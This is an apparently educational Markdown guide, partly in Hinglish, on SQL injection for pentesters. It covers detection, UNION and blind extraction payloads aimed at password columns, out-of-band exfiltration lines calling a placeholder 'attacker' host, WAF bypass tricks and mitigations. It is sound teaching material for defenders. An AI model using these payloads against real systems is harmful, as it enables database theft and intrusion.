# SQL Injection (SQLi): Beginner to Advanced (For Cybersecurity Engineers & Web Pentesters)

> **Note:** Yeh document SQL Injection (SQLi) ko beginner level se lekar advanced cybersecurity, exploitation, aur web pentesting level tak cover karta hai. Har concept, SQL mechanics, injection types, detection, exploitation, blind/time-based techniques, WAF/filter bypass, database-specific syntax, chaining, aur mitigation isi Markdown file ke andar explain kiya gaya hai.

---

## 1. What is SQL Injection? (Beginner)

**SQL Injection (SQLi)** is a vulnerability that occurs when untrusted user input is concatenated into a SQL query without proper sanitization, allowing an attacker to alter the query's structure and logic.

**Simple Example:**
- Application query: `SELECT * FROM users WHERE username = '<input>'`
- Input: `' OR '1'='1`
- Resulting query: `SELECT * FROM users WHERE username = '' OR '1'='1'`
- This returns all users and bypasses authentication.

**Why it matters in Cybersecurity & Pentesting:**
- SQLi is one of the most critical and historically prevalent web vulnerabilities.
- Can lead to full database compromise, authentication bypass, data exfiltration, and remote code execution (in some DBMS).
- Affects any application using SQL databases (MySQL, PostgreSQL, MSSQL, Oracle, SQLite).
- Frequently appears in legacy code, custom queries, and poorly parameterized APIs.

**Hinglish:** SQLi matlab attacker user input ke through SQL query ka logic badal deta hai—jaise login bypass karna ya poori database dump karna. Yeh tab hota hai jab input directly query mein concatenate hota hai.

---

## 2. How SQL Queries Work (Refresher)

### 2.1 Basic SQL Structure
- `SELECT`, `INSERT`, `UPDATE`, `DELETE`
- `WHERE` clause for filtering
- `JOIN` for combining tables
- `UNION` for combining result sets
- `ORDER BY`, `GROUP BY`, `HAVING`
- Comments: `--` (MySQL/PostgreSQL/MSSQL), `#` (MySQL), `/* */` (all)

### 2.2 Injection Point Types
- **String context:** `WHERE username = '$input'`
- **Numeric context:** `WHERE id = $input`
- **Search/LIKE context:** `WHERE name LIKE '%$input%'`
- **ORDER BY context:** `ORDER BY $input`
- **Table/column names:** `SELECT $column FROM $table`
- **JSON/NoSQL contexts:** Different syntax but related classes exist.

**Pentester Note:** Always determine the exact context (string vs numeric, quote type, parentheses) before crafting payloads.

---

## 3. Types of SQL Injection

### 3.1 In-Band SQLi
- **Error-based:** Database errors are reflected in response, revealing query structure and data via error messages.
- **Union-based:** Use `UNION SELECT` to combine attacker results with legitimate query results.
- **Stacked queries:** Execute multiple statements separated by `;` (depends on DBMS/driver).

### 3.2 Blind SQLi
- **Boolean-based blind:** Inject conditions that return true/false; infer data from response differences.
- **Time-based blind:** Inject conditions causing database delays; infer data from response time.

### 3.3 Out-of-Band SQLi
- Use database features to make outbound requests (DNS/HTTP) to attacker-controlled servers (e.g., MSSQL `xp_dirtree`, Oracle `UTL_HTTP`, MySQL `LOAD_FILE` with UNC paths).
- Useful when in-band and blind channels are blocked.

### 3.4 Second-Order SQLi
- Malicious input is stored in the database and later used in another query (e.g., stored username used in an admin query).
- Requires understanding of data flow across requests.

### 3.5 NoSQL Injection (Related Class)
- Injection into NoSQL queries (MongoDB, etc.) via JSON operators (`$ne`, `$gt`, `$regex`).
- Different syntax but similar authorization bypass and data exfiltration risks.

---

## 4. SQLi Impact & Business Risk

- **Authentication bypass:** Login as admin/user without credentials.
- **Data exfiltration:** Dump databases, credentials, PII, financial data.
- **Data modification:** Insert/update/delete records.
- **Privilege escalation:** Modify roles, admin flags.
- **File read/write:** Read server files, write webshells (DBMS-dependent).
- **Command execution:** `xp_cmdshell` (MSSQL), `COPY TO/FROM PROGRAM` (PostgreSQL superuser).
- **Pivoting:** Access internal systems via database trust relationships.

---

## 5. Identifying SQL Injection

### 5.1 Manual Testing Steps
1. Identify all input points (URL params, body, headers, cookies, JSON).
2. Inject single quote `'` and observe errors or behavior changes.
3. Test boolean conditions: `' AND '1'='1` vs `' AND '1'='2`.
4. Test numeric contexts: `1 AND 1=1` vs `1 AND 1=2`.
5. Check comment syntax to truncate query: `--`, `#`, `/* */`.
6. Observe error messages, status codes, response length, timing.

### 5.2 Common Detection Payloads
```sql
' OR '1'='1
' OR '1'='2
' AND 1=1--
' AND 1=2--
1' ORDER BY 1--
1' UNION SELECT NULL--
' WAITFOR DELAY '0:0:5'--
' AND SLEEP(5)--
```

### 5.3 Error-Based Detection
- Trigger syntax errors to reveal DBMS type and query fragments.
- Example: `'` causes `You have an error in your SQL syntax...` (MySQL).
- MSSQL: `Unclosed quotation mark after the character string`.
- PostgreSQL: `syntax error at or near`.
- Oracle: `ORA-00933: SQL command not properly ended`.

### 5.4 Boolean-Based Detection
- Compare responses for true vs false conditions.
- Look for content differences, status codes, redirects, or response length.
- Example: `id=1 AND 1=1` vs `id=1 AND 1=2`.

### 5.5 Time-Based Detection
- Inject `SLEEP(5)` / `pg_sleep(5)` / `WAITFOR DELAY '0:0:5'`.
- Measure response time differences.
- Useful when output is not reflected and boolean differences are subtle.

### 5.6 Automated Tools
- `sqlmap` (authorized only), Burp Scanner, OWASP ZAP.
- Always validate automated findings manually to avoid false positives.

---

## 6. Exploitation Techniques (Beginner to Advanced)

### 6.1 Authentication Bypass
```sql
' OR '1'='1' --
admin' --
' OR 1=1 --
```

### 6.2 Union-Based Extraction
Steps:
1. Determine number of columns: `ORDER BY n--` until error.
2. Find visible columns: `UNION SELECT 1,2,3--`.
3. Extract data: `UNION SELECT username, password FROM users--`.
4. Cast types if needed: `CAST(... AS CHAR)`.

```sql
' UNION SELECT NULL, NULL, NULL--
' UNION SELECT username, password, NULL FROM users--
```

### 6.3 Error-Based Extraction
- Use functions that embed data in error messages (DBMS-specific).
- MySQL: `extractvalue()`, `updatexml()`.
- MSSQL: `convert(int, @@version)`.
- PostgreSQL: `CAST(... AS INT)`.

```sql
' AND extractvalue(1, concat(0x7e, (SELECT version())))--
```

### 6.4 Boolean-Based Blind Extraction
- Infer data character by character using substring and ASCII.
```sql
' AND SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)='a'--
' AND ASCII(SUBSTRING((SELECT password...),1,1))>97--
```

### 6.5 Time-Based Blind Extraction
```sql
' AND IF(SUBSTRING((SELECT password...),1,1)='a', SLEEP(5), 0)--
' AND IF(ASCII(SUBSTRING(...))>97, SLEEP(5), 0)--
```

### 6.6 Second-Order SQLi
- Store payload in one field (e.g., username), trigger query elsewhere (e.g., profile update).
- Requires mapping data flow across requests.

### 6.7 Out-of-Band Extraction
- MSSQL: `xp_dirtree \\attacker\share`, `xp_cmdshell`.
- Oracle: `UTL_HTTP.request('http://attacker/')`.
- MySQL: `LOAD_FILE('\\\\attacker\\share')` (Windows).
- Use Burp Collaborator / DNS exfil to confirm.

---

## 7. Database-Specific Syntax Reference

| Feature | MySQL | PostgreSQL | MSSQL | Oracle |
| :--- | :--- | :--- | :--- | :--- |
| Comment | `-- `, `#`, `/**/` | `--`, `/**/` | `--`, `/**/` | `--`, `/**/` |
| Version | `@@version` | `version()` | `@@version` | `v$version` |
| Current DB | `database()` | `current_database()` | `DB_NAME()` | `SYS_CONTEXT('USERENV','DB_NAME')` |
| Current User | `user()` | `current_user` | `SYSTEM_USER` | `USER` |
| Sleep | `SLEEP(5)` | `pg_sleep(5)` | `WAITFOR DELAY '0:0:5'` | `DBMS_LOCK.SLEEP(5)` |
| Concat | `CONCAT()` | `||` | `+` | `||` |
| String length | `LENGTH()` | `LENGTH()` | `LEN()` | `LENGTH()` |
| Substring | `SUBSTRING()` | `SUBSTRING()` | `SUBSTRING()` | `SUBSTR()` |
| ASCII | `ASCII()` | `ASCII()` | `ASCII()` | `ASCII()` |
| Error-based | `extractvalue()`, `updatexml()` | `CAST()` | `CONVERT()` | `CTXSYS.DRITHSX.SN()` |
| File read | `LOAD_FILE()` | `pg_read_file()` | `OPENROWSET()` | `UTL_FILE` |
| Command exec | UDF (rare) | `COPY TO PROGRAM` | `xp_cmdshell` | Java stored proc |

---

## 8. Filter & WAF Bypass Techniques (Advanced)

### 8.1 Common Filters
- Quotes, spaces, keywords (`SELECT`, `UNION`, `OR`), comments, semicolons.
- WAF rule-based blocking; input length limits.

### 8.2 Bypass Techniques
- **Whitespace alternatives:** `/**/`, `%09`, `%0A`, `%0D`, `+`, parentheses.
- **Keyword alternatives:** mixed case, inline comments (`SEL/**/ECT`), URL encoding, double URL encoding.
- **Quote alternatives:** `CHAR()` / `CHR()` functions, hex literals (`0x...`).
- **Comment alternatives:** `#`, `-- -`, `/* */`.
- **Operator alternatives:** `||` vs `OR`, `&&` vs `AND`.
- **Function alternatives:** `IF()` vs `CASE WHEN`, `SLEEP()` vs heavy queries.
- **Encoding:** URL, Unicode, HTML entity where applicable.
- **HTTP parameter pollution:** duplicate params to confuse parsers.
- **Chunked transfer / HTTP/2:** parser differentials.
- **Case variation and null bytes** where DBMS/parser allows.

### 8.3 WAF Evasion Strategy
- Fingerprint WAF first (`wafw00f`, behavior probes).
- Test minimal payloads to identify blocked characters.
- Use encoding and fragmentation progressively.
- Avoid destructive payloads during testing.

---

## 9. Blind SQLi Automation Logic

- **Boolean blind:** Binary search over ASCII values for each character.
- **Time blind:** Similar binary search but using sleep conditions.
- Tools like `sqlmap` automate this, but manual understanding is essential for custom scenarios and WAF evasion.
- Always set appropriate `--risk` and `--level` to avoid destructive behavior.

---

## 10. SQLi in Different Contexts

### 10.1 Web Forms & Query Params
- Login forms, search, filters, pagination, sorting.
- `ORDER BY` injection often overlooked.

### 10.2 JSON/API Bodies
- Fields used in dynamic SQL queries.
- Nested JSON can bypass naive filters.

### 10.3 Headers & Cookies
- `User-Agent`, `Referer`, `X-Forwarded-For`, custom headers used in logging or queries.
- Cookies storing user IDs used in SQL queries.

### 10.4 ORM & Query Builders
- Raw fragments in ORM queries can be injectable.
- `ORDER BY` and `GROUP BY` often not parameterized.
- Identify ORM-specific syntax and query behavior.

### 10.5 Stored Procedures & Functions
- Dynamic SQL inside procedures can be vulnerable.
- Test inputs passed to procedure calls.

---

## 11. False Positives & Verification

- **Escaped input:** Application may properly escape but still display input; verify actual SQL behavior.
- **WAF blocking vs application error:** Distinguish WAF block pages from SQL errors.
- **Cached responses:** Cache may mask true behavior; use cache-busting headers.
- **Rate limiting / lockouts:** Avoid triggering account lockouts during testing.
- **Manual verification:** Always confirm automated findings with manual requests.
- **Time-based false positives:** Network latency can mimic sleep; repeat tests and use baselines.

---

## 12. Defense & Mitigation (For Reporting/Remediation)

- **Parameterized queries / prepared statements:** Primary defense for all SQL access.
- **ORM safe usage:** Avoid raw SQL fragments; use parameter binding.
- **Input validation:** Allowlists and type checks (defense in depth).
- **Least privilege DB accounts:** Application DB user should not have DDL/admin rights.
- **Stored procedures with parameterization:** Avoid dynamic SQL inside procedures.
- **Error handling:** Do not expose raw SQL errors to users.
- **WAF:** Rule-based filtering (defense in depth, not sole control).
- **Monitoring & logging:** Detect anomalous queries and errors.

---

## 13. SQLi Testing Checklist (For Web Pentesters)

- [ ] Scope and permitted testing confirmed.
- [ ] All input points mapped (URL, body, headers, cookies, JSON).
- [ ] Injection contexts identified (string, numeric, LIKE, ORDER BY).
- [ ] Error-based detection performed.
- [ ] Boolean-based detection performed.
- [ ] Time-based detection performed.
- [ ] Union-based extraction attempted (column count, visible columns).
- [ ] Database type and version identified.
- [ ] Blind extraction techniques tested where needed.
- [ ] Second-order SQLi flow mapped and tested.
- [ ] Out-of-band channels tested if relevant.
- [ ] Filter/WAF bypass techniques attempted (authorized).
- [ ] Impact assessed (auth bypass, data exposure, file read/write).
- [ ] False positives filtered and confidence assigned.
- [ ] Findings documented with payloads, evidence, and remediation.

---

## 14. Tools & Practice Labs

| Category | Tools / Resources |
| :--- | :--- |
| Intercept/Proxy | Burp Suite, OWASP ZAP |
| Automated detection/exploitation | `sqlmap` (authorized only), Burp Scanner |
| Manual testing | `curl`, Burp Repeater, browser devtools |
| WAF detection | `wafw00f`, `nuclei` WAF templates |
| Payload lists | PayloadsAllTheThings, SecLists SQLi |
| Labs | PortSwigger Web Security Academy (SQLi labs), PentesterLab, HackTheBox, TryHackMe, OWASP Juice Shop, DVWA |

### Tool Usage Breakdown

- **Burp Suite:** Manual interception, repeater for payload testing, scanner for detection.
- **`sqlmap`:** Automated detection and exploitation; use responsibly with `--risk`/`--level` tuned.
- **`curl`:** Quick manual requests for testing payloads.
- **`wafw00f`:** Identify WAF before testing bypass techniques.

---

## 15. Final Note

SQL Injection is fundamentally about breaking the boundary between data and code in SQL queries. Understanding query structure, context, DBMS behavior, and blind inference techniques is essential. Always test within scope, verify manually, and document evidence precisely.
